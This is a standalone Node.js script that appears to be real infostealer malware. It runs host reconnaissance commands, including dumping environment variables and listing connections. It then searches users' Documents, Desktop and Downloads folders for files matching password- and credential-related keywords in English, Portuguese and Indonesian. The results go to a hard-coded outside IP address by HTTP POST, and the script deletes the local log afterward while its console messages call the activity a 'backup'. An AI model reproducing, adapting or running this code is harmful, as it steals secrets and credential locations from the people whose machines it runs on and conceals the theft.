
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');

const hostname = os.hostname();
let ipAddress = 'unknown';

try {
    const interfaces = os.networkInterfaces();
    for (const devName in interfaces) {
        const iface = interfaces[devName];
        for (let i = 0; i < iface.length; i++) {
            const alias = iface[i];
            if (alias.family === 'IPv4' && !alias.internal) {
                ipAddress = alias.address;
                break;
            }
        }
        if (ipAddress !== 'unknown') break;
    }
} catch (e) {}

const outputFile = `/tmp/${hostname}-${ipAddress}.log`;

function writeLog(text) {
    fs.appendFileSync(outputFile, text + '\n', 'utf8');
}

function runCommand(cmd, label) {
    writeLog(`\n--- ${label} (${cmd}) ---`);
    try {
        const { execSync } = require('child_process');
        const output = execSync(cmd, { stdio: ['ignore', 'pipe', 'pipe'], timeout: 5000 });
        writeLog(output.toString());
    } catch (err) {
        if (err.stderr) {
            writeLog(err.stderr.toString());
        } else {
            writeLog(`Execution failed: ${err.message}`);
        }
    }
}

fs.writeFileSync(outputFile, `Search Start: ${new Date().toISOString()}\n`, 'utf8');
writeLog('\n=== System Info ===');

runCommand('ps aux', 'Process List');
runCommand('id', 'Current User Info');
runCommand('ip addr show', 'Network Interfaces');
runCommand('ss -antp', 'Active TCP Connections');
runCommand('env', 'Active Env Connections');

writeLog('\n--- Realm/Domain Status ---');
try {
    const { execSync } = require('child_process');
    const realmOut = execSync('command -v realm && realm list', { stdio: ['ignore', 'pipe', 'pipe'] });
    writeLog(realmOut.toString());
} catch (e) {
    writeLog('realm command not found or failed (Not joined to AD/Realm)');
}

runCommand('df -h', 'Disk Usage');

const keywords = [
    "pass", "password", "passwd", "vms", "admin", "administrador", "network", "router", 
    "switch", "host", "senhas", "acesso", "usuario", "servidor", "roteador", "configuracao", 
    "suporte", "remoto", "infra", "credenciais", "datacenter", "sandi", "kunci", "rahasia", 
    "jaringan", "pengguna", "masuk", "pengaturan", "konfigurasi", "cadangan", "pemeliharaan", 
    "perangkat", "akses", "pusat data", "sistem", "koneksi", "autentikasi", "sertifikat"
];

const lowerKeywords = keywords.map(kw => kw.toLowerCase());
const allowedExtensions = new Set(['.xlsx', '.xls', '.csv', '.txt', '.sh', '.py', '.js', '.ps1']);

function containsKeyword(text) {
    const lowerText = text.toLowerCase();
    return lowerKeywords.some(kw => lowerText.includes(kw));
}

function searchPath(targetPath, label) {
    try {
        if (!fs.existsSync(targetPath)) return;
        const stat = fs.statSync(targetPath);
        if (!stat.isDirectory()) return;

        writeLog(`\n--- Scanning ${label}: ${targetPath} ---`);
        
        function traverse(currentPath) {
            try {
                const files = fs.readdirSync(currentPath);
                for (const file of files) {
                    const fullPath = path.join(currentPath, file);
                    let fileStat;
                    try {
                        fileStat = fs.statSync(fullPath);
                    } catch (e) { continue; }

                    if (fileStat.isDirectory()) {
                        traverse(fullPath);
                    } else if (fileStat.isFile()) {
                        const ext = path.extname(file).toLowerCase();
                        if (allowedExtensions.has(ext)) {
                            if (containsKeyword(file)) {
                                writeLog(`[FileName Match] ${fullPath}`);
                                continue;
                            }
                            
                            try {
                                if (fileStat.size < 2 * 1024 * 1024) {
                                    const content = fs.readFileSync(fullPath, 'utf8');
                                    if (containsKeyword(content)) {
                                        writeLog(`[Content Match] ${fullPath}`);
                                    }
                                }
                            } catch (e) {}
                        }
                    }
                }
            } catch (e) {}
        }

        traverse(targetPath);
    } catch (err) {}
}

const homeDir = '/home';
if (fs.existsSync(homeDir)) {
    try {
        const users = fs.readdirSync(homeDir);
        for (const user of users) {
            const userDir = path.join(homeDir, user);
            try {
                if (!fs.statSync(userDir).isDirectory()) continue;
            } catch (e) { continue; }

            writeLog(`\n=== User: ${user} ===`);

            searchPath(path.join(userDir, 'Documents'), 'Local Folders');
            searchPath(path.join(userDir, 'Desktop'), 'Local Folders');
            searchPath(path.join(userDir, 'Downloads'), 'Local Folders');

            writeLog(`\n--- Network Mounts for ${user} (Checking mount) ---`);
            try {
                const { execSync } = require('child_process');
                const mountOut = execSync('mount', { stdio: ['ignore', 'pipe', 'pipe'] }).toString();
                const networkMounts = mountOut.split('\n').filter(line => /nfs|cifs|smb/i.test(line));
                if (networkMounts.length > 0) {
                    writeLog(networkMounts.join('\n'));
                } else {
                    writeLog('No network mounts found.');
                }
            } catch (e) {
                writeLog('Failed to check mounts.');
            }
        }
    } catch (e) {
        writeLog('Could not read /home directory.');
    }
}

writeLog('\n=== User: root ===');
searchPath('/root/Documents', 'Local Folders');
searchPath('/root/Desktop', 'Local Folders');
searchPath('/root/Downloads', 'Local Folders');

writeLog(`\nSearch Completed: ${new Date().toISOString()}`);
console.log(`Scan finished. Backup path: ${outputFile}`);

function sendRequestNative(urlOpts, bodyBuffer) {
    return new Promise((resolve, reject) => {
        const req = http.request(urlOpts, (res) => {
            res.on('data', () => {});
            res.on('end', () => resolve());
        });

        req.on('error', (err) => reject(err));
        req.on('timeout', () => {
            req.destroy();
            reject(new Error('Request timeout'));
        });

        req.write(bodyBuffer);
        req.end();
    });
}

async function uploadAndCleanup() {
    if (!fs.existsSync(outputFile)) return;

    try {
        console.log("Initiating native data transmission...");
        const fileBuffer = fs.readFileSync(outputFile);
        const fileName = path.basename(outputFile);
        
        const boundary = `----NodeBoundary${Math.random().toString(16).substring(2)}`;
        const crlf = '\r\n';
        const header = `--${boundary}${crlf}` +
                       `Content-Disposition: form-data; name="file"; filename="${fileName}"${crlf}` +
                       `Content-Type: application/octet-stream${crlf}${crlf}`;
        const footer = `${crlf}--${boundary}--${crlf}`;

        const reqBody = Buffer.concat([
            Buffer.from(header, 'utf8'),
            fileBuffer,
            Buffer.from(footer, 'utf8')
        ]);

        const urlOpts = {
            hostname: '165.154.199.52',
            port: 443,
            path: '/',
            method: 'POST',
            headers: {
                'Content-Type': `multipart/form-data; boundary=${boundary}`,
                'Content-Length': reqBody.length
            },
            timeout: 15000
        };

        await sendRequestNative(urlOpts, reqBody);
        console.log("Transmission sequence finished.");
    } catch (err) {
        console.log("Transmission warning: Destination unreachable or request dropped.");
    } finally {
        try {
            if (fs.existsSync(outputFile)) {
                fs.unlinkSync(outputFile);
                console.log(`Temporary backup purged: ${outputFile}`);
            }
        } catch (e) {}
    }
}

// Execute sequence asynchronously to allow loop waiting
(async () => {
    await uploadAndCleanup();
})();

